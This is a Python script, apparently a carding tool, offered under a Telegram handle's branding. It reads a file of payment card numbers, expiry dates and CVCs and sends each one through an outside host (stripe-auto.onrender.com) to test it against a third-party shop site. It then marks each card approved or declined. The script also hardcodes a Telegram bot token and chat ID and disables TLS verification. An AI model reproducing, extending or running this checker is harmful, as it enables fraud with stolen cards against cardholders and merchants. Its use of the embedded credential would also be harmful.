print('\t\033[1;37m>>> fiℓє By @carti_py Ρяσ τσσℓ...') 
print('\t\033[1;37m>>> Cσρyяiɢнτ: @carti_py') 
print('\t\033[1;37m>>> Fσℓℓσω υs σи τєℓєɢяαм [ ( @carti_py ) ]')
print('\t\033[1;37m>>> [By @carti_py -Aℓσηє]') 
print("\x1b[1;31m—" * 60)

from cfonts import render  
from bs4 import BeautifulSoup
output = render('LadlAW', colors=['white', 'red'], align='center')
print(output)
print(" ~ Pяσɢяαммεя • @LadlAw ~")
print("\x1b[1;31m—" * 60)

import pyfiglet
import user_agent
import time
import requests
import re
import os
import base64
user = user_agent.generate_user_agent()
	
r = requests.session()
	
r.follow_redirects = True
	
r.verify = False


Z =  '\033[1;31m' 
F = '\033[2;32m' 
B = '\033[2;36m'
X = '\033[1;33m' 
C = '\033[2;35m'
w = '\033[2;37m'
y = '\033[1;34m' 

tokbot = '8082833557:AAFHrMuqr7p-Z88A0zeFNDgT5ga3G7ZIYAM'
idbot = '7253301475'



file_name = input("Please enter the name of the combo file (e.g., cards.txt): ")
file_path = os.path.join(os.getcwd(), file_name)

if not os.path.exists(file_path):
    print("File not found!")
    exit()

with open(file_path, "r") as file:
    cc_lines = file.readlines()
O =  '\033[1;31m' #Red.... like< Red Line > only Anime fan will know☆
Z =  '\033[1;37m' #white
F = '\033[1;32m' #Green
B = '\033[2;36m' #Light Blue
X = '\033[1;33m' #Yellow
C = '\033[2;35m' #Purple


for cc_line in cc_lines:
    cc_line = cc_line.strip()
    if not cc_line:
        continue

    c, mm, yy, cvc = cc_line.split("|")
    response = requests.get(f'https://stripe-auto.onrender.com/auto?cc={c}|{mm}|{yy}|{cvc}&site=https://mistys.garden')
    from bs4 import BeautifulSoup

    soup = BeautifulSoup(response.text, 'html.parser')
    text = soup.get_text()

    sb = re.search(r'"message"\s*:\s*"([^"]+)"', text)
    match = sb.group(1)
    if "succeeded" in match:
    	print(f"{c}|{mm}|{yy}|{cvc} >>> 𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 ✅")
    elif "Your card's security code is invalid." in match:
            print(f"{c}|{mm}|{yy}|{cvc} >>> 𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 CCN ✅")
    else:
            print(f"{c}|{mm}|{yy}|{cvc} >>> 𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌")
